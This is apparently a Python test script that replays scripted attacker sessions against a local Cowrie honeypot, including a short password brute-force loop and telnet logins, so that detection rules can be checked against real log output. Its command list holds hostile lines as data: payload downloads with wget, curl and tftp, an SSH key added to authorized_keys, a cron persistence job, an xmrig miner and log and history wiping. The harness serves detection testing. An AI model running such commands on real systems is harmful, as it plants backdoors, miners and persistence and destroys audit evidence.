"""Scripted sessions against the LOCAL Cowrie container.

These prove that the real Cowrie log format matches what the rules and the
sample generator expect. The target is hard-coded to 127.0.0.1 on purpose:
this must never be pointed at anyone else's machine. Addresses inside the
commands are RFC 5737 documentation addresses, which are never routed.
"""

from __future__ import annotations

import socket
import time
from collections.abc import Iterable
from concurrent.futures import ThreadPoolExecutor

HOST = "127.0.0.1"
SSH_PORT = 2222
TELNET_PORT = 2223

# One session per detection, plus a harmless one.
SCRIPTS: dict[str, list[str]] = {
    "benign": ["ls", "pwd", "echo hello", "exit"],
    "discovery": ["uname -a", "cat /proc/cpuinfo", "nproc"],
    "download": [
        "cd /tmp; wget http://192.0.2.10/sample.sh",
        "curl -O http://192.0.2.10/sample.sh",
        "tftp -g -r sample.sh 192.0.2.10",
    ],
    "authorized_keys": [
        'mkdir -p ~/.ssh; echo "ssh-ed25519 AAAATESTKEY lab" >> ~/.ssh/authorized_keys'
    ],
    "cron": ['(crontab -l; echo "* * * * * /tmp/sample.sh") | crontab -'],
    "miner": ["./xmrig -o stratum+tcp://pool.example.com:3333 --donate-level 1"],
    "clearing": ["history -c; rm -f ~/.bash_history", "echo > /var/log/wtmp"],
}


def _ssh_login(username: str, password: str):
    import paramiko

    transport = paramiko.Transport((HOST, SSH_PORT))
    transport.start_client(timeout=15)
    try:
        transport.auth_password(username, password)
    except paramiko.AuthenticationException:
        transport.close()
        return None
    return transport


def _run_script(commands: list[str]) -> None:
    import paramiko

    # Cowrie ends the connection after one exec request, as many bots expect,
    # so every command gets its own connection.
    for command in commands:
        transport = _ssh_login("root", "admin123")
        if transport is None:
            raise RuntimeError("lab login was refused; is the userdb mounted?")
        try:
            channel = transport.open_session(timeout=15)
            channel.settimeout(20)
            channel.exec_command(command)
            while channel.recv(4096):
                pass
        except paramiko.SSHException:
            # Cowrie may hang up before the exec reply arrives. Whether the
            # command was really recorded is checked afterwards by missing().
            pass
        finally:
            transport.close()


def _brute_force() -> None:
    for i in range(9):
        if _ssh_login("root", f"wrong-{i}") is not None:
            raise RuntimeError("a wrong password was accepted")
    transport = _ssh_login("root", "admin123")
    if transport:
        transport.close()


def _telnet() -> None:
    def expect(sock: socket.socket, marker: bytes) -> None:
        data = b""
        while marker not in data:
            chunk = sock.recv(1024)
            if not chunk:
                raise RuntimeError(f"telnet closed before {marker!r}")
            data += chunk

    with socket.create_connection((HOST, TELNET_PORT), timeout=20) as sock:
        for password in (b"nope", b"admin"):
            expect(sock, b"ogin: ")
            sock.sendall(b"admin\r\n")
            expect(sock, b"assword: ")
            sock.sendall(password + b"\r\n")
        time.sleep(1)
        sock.sendall(b"uname -a\r\nexit\r\n")
        time.sleep(1)


def run() -> None:
    jobs = {"brute_force": _brute_force, "telnet": _telnet}
    jobs |= {name: (lambda c=cmds: _run_script(c)) for name, cmds in SCRIPTS.items()}
    with ThreadPoolExecutor(max_workers=4) as pool:
        futures = {name: pool.submit(job) for name, job in jobs.items()}
    for name, future in futures.items():
        future.result()
        print(f"  {name}: done")


def missing(events: Iterable[dict]) -> list[str]:
    """Scripted commands that do not appear in the given Cowrie events."""
    seen = {e.get("input") for e in events if e.get("eventid") == "cowrie.command.input"}
    return [c for commands in SCRIPTS.values() for c in commands if c not in seen]
